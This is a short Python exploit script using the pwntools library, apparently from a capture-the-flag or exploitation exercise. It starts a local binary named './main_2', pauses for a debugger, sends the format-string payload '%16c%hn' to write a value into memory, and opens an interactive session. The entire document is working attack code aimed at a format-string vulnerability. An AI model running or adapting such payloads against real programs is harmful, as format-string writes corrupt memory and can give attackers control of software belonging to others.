from pwn import*

elf = context.binary = ELF('./main_2')
io = process()

pause()

payload = b'%16c%hn'
io.sendline(payload)

io.interactive()
